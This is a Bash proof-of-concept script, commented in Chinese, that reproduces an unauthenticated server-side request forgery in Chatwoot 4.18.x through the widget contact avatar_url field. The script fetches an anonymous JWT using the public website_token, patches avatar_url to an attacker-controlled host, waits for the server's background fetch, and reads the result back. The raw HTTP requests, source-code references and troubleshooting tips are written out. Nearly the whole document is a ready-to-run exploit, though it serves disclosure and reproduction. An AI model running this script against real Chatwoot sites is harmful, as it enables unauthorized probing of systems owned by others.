#!/usr/bin/env bash
# Chatwoot 4.18.x —— widget 匿名会话 avatar_url 未授权 SSRF 复现
#
# 前置：
#   1) 目标站点公开 website_token（前端 chunk 里 chatwootSDK.run({websiteToken:"..."})）
#   2) 攻击者可控的 HTTP(S) 图片服务，返回 image/png 等图片类型
#      （自建 VPS + python3 -m http.server，或 webhook.site 临时 token）
#   3) 直连出口：curl 一律 --noproxy '*'，避免本机代理造成假阳性/掩盖真实源 IP
#
# 用法：
#   bash chatwoot_avatar_ssrf.sh https://support.example.com <WEBSITE_TOKEN> \
#        'http://<ATTACKER_VPS>:18089/apple-icon.png?x=rnd123'
#
# 说明：整条链无需任何账号/口令/HMAC —— website_token 是公开的，
#       匿名 JWT 随 widget 页面一起下发。

set -u
B="${1:?usage: $0 <base_url> <website_token> <attacker_image_url>}"
T="${2:?website_token}"
IMG="${3:?attacker image url}"
UA="${UA:-Mozilla/5.0}"

echo "=== 1) 用公开 website_token 换匿名会话 JWT（无需认证） ==="
HTML=$(curl -s --noproxy '*' -A "$UA" "$B/widget?website_token=$T")
JWT=$(printf '%s' "$HTML" | grep -o "window.authToken = '[^']*'" | sed "s/window.authToken = '//;s/'$//")
if [ -z "${JWT:-}" ]; then
  echo "[!] 未取到 authToken：核对 website_token 是否正确、站点是否仍在线"
  exit 1
fi
echo "[+] authToken len=${#JWT}"

echo "=== 2) PATCH avatar_url 写入任意 URL（服务端随后异步取图） ==="
curl -s --noproxy '*' -X PATCH "$B/api/v1/widget/contact?website_token=$T" \
  -H "X-Auth-Token: $JWT" \
  -H 'Content-Type: application/json' \
  -A "$UA" \
  -d "{\"avatar_url\":\"$IMG\"}"
echo

echo "=== 3) 等待 Avatar::AvatarFromUrlJob 执行（异步，3-10s） ==="
sleep 6

echo "=== 4) 发一条 outgoing 消息，回读 sender.thumbnail ==="
curl -s --noproxy '*' -X POST "$B/api/v1/widget/messages?website_token=$T" \
  -H "X-Auth-Token: $JWT" \
  -H 'Content-Type: application/json' \
  -A "$UA" \
  -d '{"content":"avatar ssrf readback","message_type":"outgoing"}' \
  | python3 -c 'import sys,json;d=json.load(sys.stdin);s=d.get("sender") or {};print("thumbnail:",s.get("thumbnail"))' 2>/dev/null

echo
echo "=== 判据 ==="
echo "1) 你的图片服务 access log 出现来自【目标服务器公网出口 IP】的 GET，UA 含 Ruby  → SSRF 成立"
echo "2) 上面 thumbnail 非空（…/rails/active_storage/representations/redirect/<signed>/…）"
echo "   → 服务端确实取到了图片并 attach 为头像，闭环"
echo "3) 若 last_avatar_sync_at 有更新但 thumbnail 为空 → job 执行了但取回失败，"
echo "   多为私有地址被 ssrf_filter 拦截 / 非 image 内容 / 目标不可达；不要当成内网突破"

# ---------------------------------------------------------------------------
# 原始请求形态（curl 之外的环境可直接照抄）
#
# GET /widget?website_token=<WEBSITE_TOKEN> HTTP/1.1
# Host: <target>
# → 200，正文内 window.authToken = '<JWT>'
#
# PATCH /api/v1/widget/contact?website_token=<WEBSITE_TOKEN> HTTP/2
# Host: <target>
# X-Auth-Token: <JWT>
# Content-Type: application/json
#
# {"avatar_url":"http://<ATTACKER_VPS>:18089/apple-icon.png?x=rnd123"}
# → 200 {"id":<contact_id>,"has_email":false,"has_name":true,"has_phone_number":false}
#
# 服务端异步：GET http://<ATTACKER_VPS>:18089/apple-icon.png?x=rnd123 HTTP/1.1
#   UA: Ruby   （Avatar::AvatarFromUrlJob → SafeFetch::Fetcher → SsrfFilter）
#
# POST /api/v1/widget/messages?website_token=<WEBSITE_TOKEN> HTTP/2
# X-Auth-Token: <JWT>
# {"content":"avatar ssrf readback","message_type":"outgoing"}
# → 200，sender.thumbnail = "https://<target>/rails/active_storage/representations/redirect/<signed>/..."
#
# ---------------------------------------------------------------------------
# 源码依据（chatwoot v4.18.0）
#   app/controllers/api/v1/widget/contacts_controller.rb  permitted params 含 :avatar_url
#   app/actions/contact_identify_action.rb#enqueue_avatar_job
#   app/jobs/avatar/avatar_from_url_job.rb
#   lib/safe_fetch/fetcher.rb   allow_private_network? 为 false 时走 SsrfFilter 公网校验
#   Gemfile.lock: ssrf_filter (1.5.0)
#
# 常见失败原因
#   · 取不到 authToken：website_token 过期/站点关闭 widget、页面改版取值正则失配
#   · job 不执行：contact 无变化（avatar_url 与上次相同，被 hash 判重跳过）→ 换随机 query
#   · 无出站：目标侧 egress 被防火墙限制，或 URL 非 http(s)
#   · 回读为空但 avatar_url_hash/last_avatar_sync_at 变了：私网/回环被 ssrf_filter 拦，
#     或返回内容非 image/*（job 只接受图片）
#   · 想外带文本：本链做不到 —— 服务端只把内容当图片处理，响应不回显原始 body
